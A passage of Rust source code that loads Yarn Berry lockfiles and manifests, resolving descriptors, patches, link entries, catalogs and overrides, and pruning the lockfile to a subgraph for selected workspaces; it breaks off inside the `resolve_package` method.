mod de;
mod identifiers;
mod protocol_resolver;
mod resolution;
mod ser;

use std::{
    any::Any,
    collections::{HashMap, HashSet},
    iter,
    sync::Arc,
};

use de::Entry;
use identifiers::{Descriptor, Ident, Locator};
use percent_encoding::percent_decode_str;
use protocol_resolver::DescriptorResolver;
use rustc_hash::FxHashMap;
use semver::Version;
use serde::{
    Deserialize, Serialize,
    de::{MapAccess, Visitor},
    ser::SerializeMap,
};
use thiserror::Error;
use turbopath::RelativeUnixPathBuf;

use self::resolution::{Resolution, parse_resolution};
use super::Lockfile;

#[derive(Debug, Error)]
pub enum Error {
    #[error("Unable to parse yaml: {0}")]
    Parse(#[from] serde_yaml_ng::Error),
    #[error("Unable to parse identifier: {0}")]
    Identifiers(#[from] identifiers::Error),
    #[error("Unable to find original package in patch locator {0}")]
    PatchMissingOriginalLocator(Locator<'static>),
    #[error("Unable to parse resolutions field: {0}")]
    Resolutions(#[from] resolution::Error),
    #[error("Unable to find entry for {0}")]
    MissingPackageForLocator(Locator<'static>),
    #[error("Unable to find descriptors for patch locator {0}")]
    MissingDescriptorsForPatchLocator(Locator<'static>),
    #[error("Unable to find any locator for {0}")]
    MissingLocator(Descriptor<'static>),
    #[error("Descriptor collision {descriptor} and {other}")]
    DescriptorCollision {
        descriptor: Descriptor<'static>,
        other: String,
    },
    #[error("Unable to parse patch descriptor {descriptor} for patch locator {locator}")]
    InvalidPatchDescriptor {
        descriptor: Box<Descriptor<'static>>,
        locator: Box<Locator<'static>>,
    },
    #[error("Unable to parse as patch reference: {0}")]
    InvalidPatchReference(String),
    #[error("Package '{name}' not found in catalog '{catalog}'")]
    MissingCatalogEntry { name: String, catalog: String },
}

// We depend on BTree iteration being sorted for correct serialization
type Map<K, V> = std::collections::BTreeMap<K, V>;

type SharedLocator = Arc<Locator<'static>>;

type CatalogMap = Map<String, Map<String, String>>;
// See the `overrides` field of `BerryLockfile` for why overrides are grouped
// by the unscoped name of the dependency they target.
type OverridesByName = HashMap<String, Vec<(Resolution, String)>>;
type PackageExtensionMap = Map<String, Map<String, String>>;
type ManifestParts = (Vec<(Resolution, String)>, CatalogMap, PackageExtensionMap);

/// A root manifest's Berry resolution entries in declaration order.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct BerryResolutionMap(Vec<(String, String)>);

impl BerryResolutionMap {
    pub fn retain(&mut self, mut predicate: impl FnMut(&String, &String) -> bool) {
        self.0.retain(|(key, value)| predicate(key, value));
    }
}

impl FromIterator<(String, String)> for BerryResolutionMap {
    fn from_iter<T: IntoIterator<Item = (String, String)>>(iter: T) -> Self {
        Self(iter.into_iter().collect())
    }
}

impl IntoIterator for BerryResolutionMap {
    type Item = (String, String);
    type IntoIter = std::vec::IntoIter<Self::Item>;

    fn into_iter(self) -> Self::IntoIter {
        self.0.into_iter()
    }
}

impl<'a> IntoIterator for &'a BerryResolutionMap {
    type Item = &'a (String, String);
    type IntoIter = std::slice::Iter<'a, (String, String)>;

    fn into_iter(self) -> Self::IntoIter {
        self.0.iter()
    }
}

impl Serialize for BerryResolutionMap {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut map = serializer.serialize_map(Some(self.0.len()))?;
        for (key, value) in &self.0 {
            map.serialize_entry(key, value)?;
        }
        map.end()
    }
}

impl<'de> Deserialize<'de> for BerryResolutionMap {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct ResolutionMapVisitor;

        impl<'de> Visitor<'de> for ResolutionMapVisitor {
            type Value = BerryResolutionMap;

            fn expecting(&self, formatter: &mut std::fmt::Formatter) -> std::fmt::Result {
                formatter.write_str("a map of Berry resolution selectors to references")
            }

            fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Self::Value, A::Error> {
                let capacity = map.size_hint().unwrap_or(0);
                let mut entries: Vec<(String, String)> = Vec::with_capacity(capacity);
                // Selectors come from a manifest, so a scan of the entries already seen
                // is quadratic in their count. Index them instead.
                let mut indices: HashMap<String, usize> = HashMap::with_capacity(capacity);
                while let Some((key, value)) = map.next_entry::<String, String>()? {
                    if let Some(&index) = indices.get(&key) {
                        // A repeated selector keeps its first position and last value.
                        entries[index].1 = value;
                    } else {
                        indices.insert(key.clone(), entries.len());
                        entries.push((key, value));
                    }
                }
                Ok(BerryResolutionMap(entries))
            }
        }

        deserializer.deserialize_map(ResolutionMapVisitor)
    }
}

#[derive(Debug)]
pub struct BerryLockfile {
    // Lockfile metadata only: packages are moved into `locator_package`.
    data: LockfileData,
    resolutions: Map<Descriptor<'static>, SharedLocator>,
    // Descriptors whose reference carries a `::` params section, keyed by the
    // same descriptor with the params dropped. Yarn appends them to `link:`,
    // `portal:`, `file:` and patched resolutions while a manifest declares
    // those dependencies without, so an edge resolved from a manifest only
    // matches an entry through this map. None marks ambiguous stripped ranges.
    without_params: Map<Descriptor<'static>, Option<Descriptor<'static>>>,
    // Yarn qualifies link locators by the package that declared the link. The
    // dependency descriptor omits that qualifier, so keep a scoped alias for
    // dependency lookup without changing the lockfile descriptor we serialize.
    // Unlike `without_params`, this resolves a stripped range that is shared by
    // several parents, since the declaring package identifies the entry.
    // Grouped by parent locator so merged entries hash and store the parent once.
    link_resolutions: HashMap<SharedLocator, HashMap<Descriptor<'static>, Descriptor<'static>>>,
    // A mapping from descriptors without protocols to a range with a protocol
    resolver: DescriptorResolver,
    locator_package: Map<SharedLocator, BerryPackage>,
    // Map of regular locators to patch locators that apply to them
    patches: Map<SharedLocator, SharedLocator>,
    // Descriptors that come from package extensions.
    extensions: HashSet<Descriptor<'static>>,
    // Project-defined package extensions and the descriptors they inject.
    project_extensions: Vec<(Descriptor<'static>, Vec<Descriptor<'static>>)>,
    // Package overrides from the root package.json `resolutions` field,
    // grouped by the unscoped name of the dependency each override targets.
    // Override matching runs for every dependency edge during lockfile
    // parsing (`populate_extensions`) and again during transitive closure
    // calculation, so scanning every override per edge is
    // O(edges x overrides). Grouping by target name turns that scan into a
    // single hash lookup per edge. Each bucket preserves root manifest
    // declaration order so the first matching override wins, and overrides
    // targeting other names can never
    // match. `Arc` makes the per-`subgraph` clone a refcount bump.
    overrides: Arc<OverridesByName>,
    // Map from workspace paths to package locators
    workspace_path_to_locator: HashMap<String, SharedLocator>,
    // Yarn 4+ catalog support
    catalogs: Arc<CatalogMap>,
}

// This is the direct representation of the lockfile as it appears on disk.
// More internal tracking is required for effectively altering the lockfile
#[derive(Debug, Clone, Deserialize)]
#[serde(try_from = "Map<String, Entry>")]
pub struct LockfileData {
    metadata: Metadata,
    packages: Map<String, BerryPackage>,
}

#[derive(Debug, PartialEq, Eq, Hash, PartialOrd, Ord, Clone)]
struct Metadata {
    version: String,
    cache_key: Option<String>,
}

#[derive(Debug, PartialEq, Eq, Default, Clone)]
struct BerryPackage {
    version: String,
    language_name: Option<String>,
    dependencies: Option<Map<String, String>>,
    peer_dependencies: Option<Map<String, String>>,
    dependencies_meta: Option<Map<String, DependencyMeta>>,
    peer_dependencies_meta: Option<Map<String, DependencyMeta>>,
    // Structured metadata we need to persist
    bin: Option<Map<String, String>>,
    link_type: Option<String>,
    resolution: String,
    checksum: Option<String>,
    conditions: Option<String>,
}

#[derive(Debug, Default, Deserialize, PartialEq, Eq, Hash, PartialOrd, Ord, Clone, Copy)]
struct DependencyMeta {
    optional: Option<bool>,
    unplugged: Option<bool>,
    built: Option<bool>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct BerryManifest {
    resolutions: Option<BerryResolutionMap>,
    // Yarn 4+ catalog support - default catalog
    catalog: Option<Map<String, String>>,
    // Yarn 4+ catalog support - named catalogs
    catalogs: Option<Map<String, Map<String, String>>>,
    // Dependencies injected by project-level packageExtensions.
    package_extensions: Option<Map<String, Map<String, String>>>,
}

fn builtin_dependency_extension_is_needed(
    descriptor: &Descriptor,
    package_names: &HashSet<String>,
) -> bool {
    // https://github.com/yarnpkg/berry/blob/master/packages/yarnpkg-extensions/sources/index.ts
    descriptor.ident.to_string() == "@babel/types"
        && descriptor.range == "npm:^7.8.3"
        && package_names.contains("@babel/parser")
}

fn link_descriptor_alias(descriptor: &Descriptor<'static>) -> Option<Descriptor<'static>> {
    if descriptor.protocol() != Some("link") {
        return None;
    }

    let range = descriptor
        .range
        .split_once("::locator=")
        .map_or(descriptor.range.as_ref(), |(range, _)| range);
    Some(Descriptor {
        ident: descriptor.ident.clone(),
        range: range.to_string().into(),
    })
}

fn link_parent_locator(locator: &Locator<'static>) -> Option<Locator<'static>> {
    if !locator.reference.starts_with("link:") {
        return None;
    }

    let (_, encoded_parent) = locator.reference.rsplit_once("::locator=")?;
    let decoded_parent = percent_decode_str(encoded_parent).decode_utf8().ok()?;
    Locator::try_from(decoded_parent.as_ref())
        .ok()
        .map(|locator| locator.as_owned())
}

impl BerryLockfile {
    pub fn load(contents: &[u8], manifest: Option<BerryManifest>) -> Result<Self, super::Error> {
        let data = LockfileData::from_bytes(contents)?;
        let lockfile = BerryLockfile::new(data, manifest)?;
        Ok(lockfile)
    }

    pub fn new(lockfile: LockfileData, manifest: Option<BerryManifest>) -> Result<Self, Error> {
        let mut patches = Map::new();
        let mut locator_package = Map::new();
        let mut descriptor_locator = Map::new();
        let mut without_params = Map::new();
        let mut link_resolutions: HashMap<
            SharedLocator,
            HashMap<Descriptor<'static>, Descriptor<'static>>,
        > = HashMap::new();
        let mut resolver = DescriptorResolver::default();
        let mut workspace_path_to_locator = HashMap::new();
        let mut interned_locators: HashSet<SharedLocator> = HashSet::new();
        let mut intern_locator = |locator: Locator<'static>| -> SharedLocator {
            if let Some(existing) = interned_locators.get(&locator) {
                Arc::clone(existing)
            } else {
                let shared = Arc::new(locator);
                interned_locators.insert(Arc::clone(&shared));
                shared
            }
        };
        // Packages move into `locator_package`, the only place they are read
        // after construction; `data` keeps just the metadata. `lockfile()`
        // rebuilds the on-disk package map from `locator_package` for encoding.
        let LockfileData { metadata, packages } = lockfile;
        for (key, package) in packages {
            let locator =
                intern_locator(Locator::try_from(package.resolution.as_str())?.as_owned());
            let link_parent = link_parent_locator(&locator).map(&mut intern_locator);

            if locator.patch_file().is_some() {
                let original_locator = locator
                    .patched_locator()
                    .ok_or_else(|| Error::PatchMissingOriginalLocator(locator.as_ref().clone()))?;
                patches.insert(
                    intern_locator(original_locator.as_owned()),
                    Arc::clone(&locator),
                );
            }

            if let Some(path) = locator.reference.strip_prefix("workspace:") {
                workspace_path_to_locator.insert(path.to_string(), Arc::clone(&locator));
            }

            let mut parent_links = link_parent
                .as_ref()
                .map(|parent| link_resolutions.entry(Arc::clone(parent)).or_default());

            for descriptor in Descriptor::from_lockfile_key(&key) {
                let descriptor = descriptor?;
                if let Some(other) = resolver.insert(&descriptor) {
                    Err(Error::DescriptorCollision {
                        descriptor: descriptor.clone().into_owned(),
                        other,
                    })?;
                }
                let descriptor = descriptor.into_owned();
                if let Some(stripped) = descriptor.without_params() {
                    // Params can bind relative paths to different parents. Do not
                    // select an arbitrary package when the stripped range is ambiguous.
                    without_params
                        .entry(stripped)
                        .and_modify(|entry| *entry = None)
                        .or_insert_with(|| Some(descriptor.clone()));
                }
                if let (Some(links), Some(alias)) = (
                    parent_links.as_deref_mut(),
                    link_descriptor_alias(&descriptor),
                ) {
                    links.insert(alias, descriptor.clone());
                }
                descriptor_locator.insert(descriptor, Arc::clone(&locator));
            }

            locator_package.insert(locator, package);
        }

        let (overrides, catalogs, package_extensions) = if let Some(manifest) = manifest {
            manifest.into_parts()?
        } else {
            (Vec::new(), Map::new(), Map::new())
        };

        let mut this = Self {
            data: LockfileData {
                metadata,
                packages: Map::new(),
            },
            resolutions: descriptor_locator,
            without_params,
            link_resolutions,
            locator_package,
            resolver,
            patches,
            overrides: Arc::new(group_overrides_by_name(overrides)),
            extensions: Default::default(),
            project_extensions: Vec::new(),
            workspace_path_to_locator,
            catalogs: Arc::new(catalogs),
        };

        this.populate_extensions()?;
        this.populate_project_extensions(package_extensions)?;

        Ok(this)
    }

    fn populate_extensions(&mut self) -> Result<(), Error> {
        // Only membership matters (the survivors feed the unordered
        // `extensions` set).
        let mut possible_extensions: HashSet<_> = self
            .resolutions
            .keys()
            .filter(|descriptor| matches!(descriptor.protocol(), Some("npm")))
            .collect();
        for (locator, package) in &self.locator_package {
            for (name, range) in package.dependencies.iter().flatten() {
                let mut descriptor = self.resolve_dependency(locator, name, range.as_ref())?;
                if descriptor.protocol().is_none()
                    && let Some(range) = self.resolver.get(&descriptor)
                {
                    descriptor.range = range.into();
                }
                possible_extensions.remove(&descriptor);
            }

            // For Yarn 4, remove any patch sources that are accounted for by a patch
            if let Some(Locator { ident, reference }) = locator.patched_locator() {
                possible_extensions.remove(&Descriptor {
                    ident,
                    range: reference,
                });
            }
        }

        self.extensions.extend(
            possible_extensions
                .into_iter()
                .map(|desc| desc.clone().into_owned()),
        );
        Ok(())
    }

    fn populate_project_extensions(
        &mut self,
        package_extensions: Map<String, Map<String, String>>,
    ) -> Result<(), Error> {
        for (selector, dependencies) in package_extensions {
            let selector = Descriptor::try_from(selector.as_str())?.into_owned();
            let dependencies = dependencies
                .into_iter()
                .map(|(name, range)| {
                    let range = self.catalog_range(&name, &range)?.unwrap_or(&range);
                    let mut descriptor = Descriptor::new(&name, range)?;
                    if descriptor.protocol().is_none()
                        && let Some(range) = self.resolver.get(&descriptor)
                    {
                        descriptor.range = range.to_string().into();
                    }
                    Ok(descriptor.into_owned())
                })
                .collect::<Result<Vec<_>, Error>>()?;
            self.project_extensions.push((selector, dependencies));
        }
        Ok(())
    }

    /// The lockfile entry a descriptor resolved from a manifest points at.
    ///
    /// Yarn appends a `::` params section to some resolutions (`link:`,
    /// `portal:` and `file:` entries carry `::locator=<workspace locator>`,
    /// patched ones add `::version=..&hash=..`), which a manifest never
    /// declares, so a dependency edge matches the entry with the params
    /// dropped when no entry carries its exact reference.
    fn lockfile_entry(
        &self,
        descriptor: &Descriptor<'static>,
    ) -> Option<(&Descriptor<'static>, &SharedLocator)> {
        if let Some(entry) = self.resolutions.get_key_value(descriptor) {
            return Some(entry);
        }
        let resolved = self.without_params.get(descriptor)?.as_ref()?;
        self.resolutions.get_key_value(resolved)
    }

    /// Like [`Self::lockfile_entry`], but uses the declaring package to pick a
    /// `link:` entry when several parents share the same stripped descriptor.
    fn lockfile_entry_from<'a>(
        &'a self,
        descriptor: &Descriptor<'static>,
        parent: &Locator,
    ) -> Option<(&'a Descriptor<'static>, &'a SharedLocator)> {
        if let Some(entry) = self.resolutions.get_key_value(descriptor) {
            return Some(entry);
        }

        if let Some(alias) = link_descriptor_alias(descriptor)
            && let Some(scoped) = self
                .link_resolutions
                .get(parent)
                .and_then(|links| links.get(&alias))
            && let Some(entry) = self.resolutions.get_key_value(scoped)
        {
            return Some(entry);
        }

        self.lockfile_entry(descriptor)
    }

    fn add_extension_descriptor(
        &self,
        descriptor: &Descriptor<'static>,
        resolutions: &mut Map<Descriptor<'static>, SharedLocator>,
    ) -> Result<(), Error> {
        let (descriptor, locator) = self
            .lockfile_entry(descriptor)
            .ok_or_else(|| Error::MissingLocator(descriptor.to_owned()))?;
        resolutions.insert(descriptor.clone(), Arc::clone(locator));

        let mut queue = vec![Arc::clone(locator)];
        while let Some(locator) = queue.pop() {
            if let Some(package) = self.locator_package.get(&locator) {
                for (name, range) in package.dependencies.iter().flatten() {
                    if let Ok(dependency) = self.resolve_dependency(&locator, name, range)
                        && let Some((dependency, dependency_locator)) =
                            self.lockfile_entry_from(&dependency, &locator)
                        && !resolutions.contains_key(dependency)
                    {
                        resolutions.insert(dependency.clone(), Arc::clone(dependency_locator));
                        queue.push(Arc::clone(dependency_locator));
                    }
                }
            }
        }

        Ok(())
    }

    // Helper function for inverting the resolution map.
    // Groups by shared `Arc` pointer first so merged entries with many
    // descriptors hash a long locator once per allocation rather than once
    // per descriptor, then merges by value so equal locators always collapse.
    fn locator_to_descriptors(&self) -> HashMap<&Locator<'static>, Vec<&Descriptor<'static>>> {
        let mut by_ptr: HashMap<
            *const Locator<'static>,
            (&Locator<'static>, Vec<&Descriptor<'static>>),
        > = HashMap::with_capacity(self.locator_package.len());

        for (descriptor, locator) in &self.resolutions {
            by_ptr
                .entry(Arc::as_ptr(locator))
                .or_insert_with(|| (locator.as_ref(), Vec::new()))
                .1
                .push(descriptor);
        }

        let mut reverse_lookup: HashMap<&Locator<'static>, Vec<&Descriptor<'static>>> =
            HashMap::with_capacity(by_ptr.len());
        for (_, (locator, descriptors)) in by_ptr {
            reverse_lookup
                .entry(locator)
                .or_default()
                .extend(descriptors);
        }

        reverse_lookup
    }

    /// Constructs a new lockfile data ready to be serialized
    pub fn lockfile(&self) -> Result<LockfileData, Error> {
        let mut packages = Map::new();
        let mut metadata = self.data.metadata.clone();
        let reverse_lookup = self.locator_to_descriptors();

        for (locator, descriptors) in reverse_lookup {
            let mut descriptors = descriptors
                .into_iter()
                .map(|d| d.to_string())
                .collect::<Vec<_>>();
            descriptors.sort();
            let key = descriptors.join(", ");

            let package = self
                .locator_package
                .get(locator)
                .ok_or_else(|| Error::MissingPackageForLocator(locator.as_owned()))?;
            packages.insert(key, package.clone());
        }

        // Yarn v6 (Berry 3.x) strips cacheKey when a pruned subgraph contains
        // only workspace packages (no checksums). Yarn v8 (Berry 4.x) always
        // keeps it. Match each version's behavior so frozen installs pass.
        if metadata.version == "6" {
            let has_checksum = packages.values().any(|pkg| pkg.checksum.is_some());
            if !has_checksum {
                metadata.cache_key = None;
            }
        }

        Ok(LockfileData { metadata, packages })
    }

    /// Produces a new lockfile containing only the given workspaces and
    /// packages
    fn subgraph(
        &self,
        workspace_packages: &[String],
        packages: &[String],
    ) -> Result<BerryLockfile, Error> {
        let reverse_lookup = self.locator_to_descriptors();

        let mut resolutions = Map::new();
        let mut patches = Map::new();

        // Include all workspace packages and their references
        for (locator, package) in &self.locator_package {
            if workspace_packages
                .iter()
                .map(|s| s.as_str())
                .chain(iter::once("."))
                .any(|path| locator.is_workspace_path(path))
            {
                //  We need to track all of the descriptors coming out the workspace
                for (name, range) in package.dependencies.iter().flatten() {
                    let dependency = self.resolve_dependency(locator, name, range.as_ref())?;
                    let (descriptor, dep_locator) = self
                        .lockfile_entry_from(&dependency, locator)
                        .ok_or_else(|| Error::MissingLocator(dependency.clone().into_owned()))?;
                    resolutions.insert(descriptor.clone(), Arc::clone(dep_locator));
                }

                // Included workspaces will always have their locator listed as a descriptor.
                // All other descriptors should show up in the other workspace package
                // dependencies.
                resolutions.insert(
                    Descriptor::from(locator.as_ref().clone()),
                    Arc::clone(locator),
                );
            }
        }

        for key in packages {
            let locator = Locator::try_from(key.as_str())?.as_owned();

            let (shared_locator, package) = self
                .locator_package
                .get_key_value(&locator)
                .ok_or(Error::MissingPackageForLocator(locator))?;

            for (name, range) in package.dependencies.iter().flatten() {
                let dependency = self.resolve_dependency(shared_locator, name, range.as_ref())?;
                let (descriptor, dep_locator) = self
                    .lockfile_entry_from(&dependency, shared_locator)
                    .ok_or_else(|| Error::MissingLocator(dependency.clone().into_owned()))?;
                resolutions.insert(descriptor.clone(), Arc::clone(dep_locator));
            }

            // If the package has an associated patch we include it in the subgraph
            if let Some(patch_locator) = self.patches.get(shared_locator) {
                patches.insert(Arc::clone(shared_locator), Arc::clone(patch_locator));
            }

            // Yarn 4 allows workspaces to depend directly on patched dependencies instead
            // of using resolutions. This results in the patched dependency appearing in the
            // closure instead of the original.
            if shared_locator.patch_file().is_some()
                && let Some((original, _)) = self
                    .patches
                    .iter()
                    .find(|(_, patch)| *patch == shared_locator)
            {
                patches.insert(Arc::clone(original), Arc::clone(shared_locator));
                // We include the patched dependency resolution
                let Locator { ident, reference } = original.as_owned();
                resolutions.insert(
                    Descriptor {
                        ident,
                        range: reference,
                    },
                    Arc::clone(original),
                );
            }
        }

        // Package extension dependencies aren't recorded on the package they extend.
        // Match their descriptors against reachable peer requirements so merged
        // lockfile entries retain only the ranges Yarn will reconstruct. Yarn's
        // @types extensions don't necessarily correspond to peer requirements,
        // so retain those when their unscoped package is a reachable
        // dependency.
        {
            let mut dependency_names = HashSet::new();
            let mut package_names = HashSet::new();
            let mut peer_descriptors = HashSet::new();
            let mut reachable_locators = Vec::new();
            for key in packages {
                if let Ok(package_locator) = Locator::try_from(key.as_str())
                    && let Some((shared_locator, package)) =
                        self.locator_package.get_key_value(&package_locator)
                {
                    reachable_locators.push(shared_locator.as_ref());
                    package_names.insert(shared_locator.ident.to_string());
                    for (name, _) in package.dependencies.iter().flatten() {
                        dependency_names.insert(name.as_str());
                    }
                    for (name, range) in package.peer_dependencies.iter().flatten() {
                        peer_descriptors.insert(self.resolve_dependency(
                            shared_locator,
                            name,
                            range,
                        )?);
                    }
                }
            }
            for (package_locator, package) in &self.locator_package {
                if workspace_packages
                    .iter()
                    .map(|path| path.as_str())
                    .chain(iter::once("."))
                    .any(|path| package_locator.is_workspace_path(path))
                {
                    reachable_locators.push(package_locator.as_ref());
                    for (name, _) in package.dependencies.iter().flatten() {
                        dependency_names.insert(name.as_str());
                    }
                    for (name, range) in package.peer_dependencies.iter().flatten() {
                        peer_descriptors.insert(self.resolve_dependency(
                            package_locator,
                            name,
                            range,
                        )?);
                    }
                }
            }

            let project_extension_descriptors = self
                .project_extensions
                .iter()
                .filter(|(selector, _)| {
                    let Ok(range) = node_semver::Range::parse(Descriptor::strip_protocol(
                        selector.range.as_ref(),
                    )) else {
                        return false;
                    };
                    reachable_locators.iter().any(|locator| {
                        locator.ident == selector.ident
                            && self
                                .locator_package
                                .get(*locator)
                                .and_then(|package| {
                                    node_semver::Version::parse(&package.version).ok()
                                })
                                .is_some_and(|version| range.satisfies(&version))
                    })
                })
                .flat_map(|(_, dependencies)| dependencies)
                .collect::<HashSet<_>>();

            for descriptor in project_extension_descriptors {
                self.add_extension_descriptor(descriptor, &mut resolutions)?;
            }

            for descriptor in &self.extensions {
                let ident = descriptor.ident.to_string();
                let needed = peer_descriptors.contains(descriptor)
                    || ident
                        .strip_prefix("@types/")
                        .is_some_and(|name| dependency_names.contains(name))
                    || builtin_dependency_extension_is_needed(descriptor, &package_names);

                if needed {
                    self.add_extension_descriptor(descriptor, &mut resolutions)?;
                }
            }
        }

        // Runs after extensions, which can introduce the primary descriptor a patch
        // applies to.
        for patch in patches.values() {
            let patch_descriptors = reverse_lookup
                .get(patch.as_ref())
                .ok_or_else(|| Error::MissingDescriptorsForPatchLocator(patch.as_ref().clone()))?;

            // For each patch descriptor we extract the primary descriptor that each patch
            // descriptor targets and check if that descriptor is present in the
            // pruned map and add it if it is present
            for patch_descriptor in patch_descriptors {
                let version = patch_descriptor.primary_version().ok_or_else(|| {
                    Error::InvalidPatchDescriptor {
                        descriptor: Box::new((*patch_descriptor).clone()),
                        locator: Box::new(patch.as_ref().clone()),
                    }
                })?;
                let primary_descriptor = Descriptor {
                    ident: patch_descriptor.ident.clone(),
                    range: version.into(),
                };

                if resolutions.contains_key(&primary_descriptor) {
                    resolutions.insert((*patch_descriptor).clone(), Arc::clone(patch));
                }
            }
        }

        Ok(Self {
            data: self.data.clone(),
            resolutions,
            without_params: self.without_params.clone(),
            link_resolutions: self.link_resolutions.clone(),
            patches,
            // We clone the following structures without any alterations and
            // rely on resolutions being correctly pruned.
            locator_package: self.locator_package.clone(),
            resolver: self.resolver.clone(),
            extensions: self.extensions.clone(),
            project_extensions: self.project_extensions.clone(),
            overrides: Arc::clone(&self.overrides),
            workspace_path_to_locator: self.workspace_path_to_locator.clone(),
            catalogs: Arc::clone(&self.catalogs),
        })
    }

    /// The version a `catalog:` reference stands for, or `None` when the range
    /// names no catalog. Yarn records the resolved version in the lockfile, so
    /// every range read from a manifest has to be translated before it is
    /// matched against a lockfile entry.
    fn catalog_range(&self, name: &str, range: &str) -> Result<Option<&str>, Error> {
        if self.catalogs.is_empty() {
            return Ok(None);
        }
        let Some(catalog_spec) = range.strip_prefix("catalog:") else {
            return Ok(None);
        };
        // catalog: with no name uses the default catalog
        let catalog_name = if catalog_spec.is_empty() {
            "default"
        } else {
            catalog_spec
        };

        self.catalogs
            .get(catalog_name)
            .and_then(|catalog| catalog.get(name))
            .map(|version| version.as_str())
            .ok_or_else(|| Error::MissingCatalogEntry {
                name: name.to_string(),
                catalog: catalog_name.to_string(),
            })
            .map(Some)
    }

    fn resolve_dependency(
        &self,
        locator: &Locator,
        name: &str,
        range: &str,
    ) -> Result<Descriptor<'static>, Error> {
        let resolved_range = self.catalog_range(name, range)?.unwrap_or(range);

        let mut dependency = Descriptor::new(name, resolved_range)?;
        // If there's no protocol we attempt to find a known one
        if dependency.protocol().is_none()
            && let Some(range) = self.resolver.get(&dependency)
        {
            dependency.range = range.to_string().into();
        }

        if !self.overrides.is_empty()
            && let Some(candidates) = self.overrides.get(dependency.ident.name())
        {
            for (resolution, reference) in candidates {
                if let Some(override_dependency) =
                    resolution.reduce_dependency(reference, &dependency, locator)
                {
                    dependency = override_dependency;
                    break;
                }
            }
        }

        // TODO Could we dedupe and wrap in Rc?
        Ok(dependency.into_owned())
    }

    /// Resolves a dependency declared by the package at `locator` to its
    /// lockfile package.
    fn resolve_package_from(
        &self,
        locator: &Locator,
        name: &str,
        version: &str,
    ) -> Result<Option<crate::Package>, crate::Error> {
        let dependency = self.resolve_dependency(locator, name, version)?;

        let Some((_, resolved)) = self.lockfile_entry_from(&dependency, locator) else {
            return Ok(None);
        };

        let package = self
            .locator_package
            .get(resolved)
            .ok_or_else(|| crate::Error::MissingPackage(dependency.to_string()))?;

        Ok(Some(crate::Package {
            key: resolved.to_string(),
            version: package.version.clone(),
        }))
    }

    /// Every locator [`BerryLockfile::locator_for_workspace_path`] can return
    /// for some workspace path (possibly with repeats).
    fn workspace_locators(&self) -> impl Iterator<Item = &Locator<'static>> {
        self.workspace_path_to_locator
            .values()
            .map(Arc::as_ref)
            .chain(
                self.locator_package
                    .keys()
                    .map(Arc::as_ref)
                    .filter(|locator| locator.reference.starts_with("workspace:")),
            )
    }

    fn locator_for_workspace_path(&self, workspace_path: &str) -> Option<&Locator<'_>> {
        self.workspace_path_to_locator
            .get(workspace_path)
            .map(Arc::as_ref)
            .or_else(|| {
                // This is an inefficient fallback we use in case our old logic was catching
                // edge cases that the eager approach misses.
                self.locator_package
                    .keys()
                    .map(Arc::as_ref)
                    .find(|locator| {
                        locator.reference.starts_with("workspace:")
                            && locator.reference.ends_with(workspace_path)
                    })
            })
    }
}

/// Groups overrides by the unscoped name of the dependency they target,
/// preserving root manifest declaration order within each bucket so the first
/// matching override wins.
fn group_overrides_by_name(overrides: Vec<(Resolution, String)>) -> OverridesByName {
    let mut by_name = OverridesByName::default();
    for (resolution, reference) in overrides {
        by_name
            .entry(resolution.target_name().to_string())
            .or_default()
            .push((resolution, reference));
    }
    by_name
}

/// Resolves transitive dependency edges for the shared closure DP.
///
/// The per-workspace closure walk resolves every transitive edge through
/// [`Lockfile::resolve_package`], which applies root `resolutions` overrides
/// with the *workspace's* locator as the depending package. Catalog lookup,
/// protocol inference, and descriptor resolution ignore that locator, and
/// unscoped overrides never consult it. Only a parent-scoped override
/// (`parent/dependency`) does, and it can only match a locator whose ident is
/// its parent ident. An edge is therefore workspace-independent unless its
/// override bucket holds a scoped override whose parent is a workspace ident;
/// such edges are reported as sensitive and the DP falls back to the walk.
struct BerryEdgeResolver<'a> {
    lockfile: &'a BerryLockfile,
    // Any workspace locator. Every workspace resolves a non-sensitive edge
    // identically, so resolving through this one is representative.
    workspace_locator: &'a Locator<'static>,
    // Override buckets (by unscoped target name) holding a parent-scoped
    // override whose parent ident belongs to a workspace.
    sensitive_targets: HashSet<&'a str>,
}

impl<'a> BerryEdgeResolver<'a> {
    fn new(lockfile: &'a BerryLockfile) -> Option<Self> {
        let workspace_locator = lockfile.workspace_locators().next()?;
        let mut sensitive_targets = HashSet::new();
        let mut workspace_idents: Option<HashSet<&Ident<'static>>> = None;
        for (target, candidates) in lockfile.overrides.iter() {
            for resolution in candidates.iter().map(|(resolution, _)| resolution) {
                let Some(parent_ident) = resolution.parent_ident() else {
                    continue;
                };
                let workspace_idents = workspace_idents.get_or_insert_with(|| {
                    lockfile
                        .workspace_locators()
                        .map(|locator| &locator.ident)
                        .collect()
                });
                if workspace_idents.contains(parent_ident) {
                    sensitive_targets.insert(target.as_str());
                    break;
                }
            }
        }
        Some(Self {
            lockfile,
            workspace_locator,
            sensitive_targets,
        })
    }
}

impl crate::TransitiveEdgeResolver for BerryEdgeResolver<'_> {
    // Descriptor/version parsing and string-keyed map lookups make each
    // resolution expensive enough to benefit from parallelism.
    fn parallel(&self) -> bool {
        true
    }

    fn resolve_edge(
        &self,
        name: &str,
        version: &str,
    ) -> Result<crate::TransitiveEdgeResolution, crate::Error> {
        // Overrides are bucketed by the unscoped name of the dependency's
        // ident, which `resolve_dependency` derives from `name` alone. An
        // unparseable name fails identically below for every workspace.
        if !self.sensitive_targets.is_empty()
            && let Ok(ident) = Ident::try_from(name)
            && self.sensitive_targets.contains(ident.name())
        {
            return Ok(crate::TransitiveEdgeResolution::WorkspaceSensitive);
        }
        Ok(crate::TransitiveEdgeResolution::Global(
            self.lockfile
                .resolve_package_from(self.workspace_locator, name, version)?,
        ))
    }
}

impl Lockfile for BerryLockfile {
    #[tracing::instrument(skip_all)]
    fn resolve_package(
        &self,
        workspace_path: &str,
        name: &str,
        version: &str,
    ) -> Result<Option<crate::Package>, crate::Error> {
        // Retrieving the workspace package is necessary in case there's a
        // workspace specific override.
        // In practice, this is extremely silly since changing the version of
        // the dependency in the workspace's package.json does the same thing.
        let workspace_locator = self
            .locator_for_workspace_path(workspace_path)
            .ok_or_else(|| crate::Error::MissingWorkspace(workspace_path.to_string()))?;

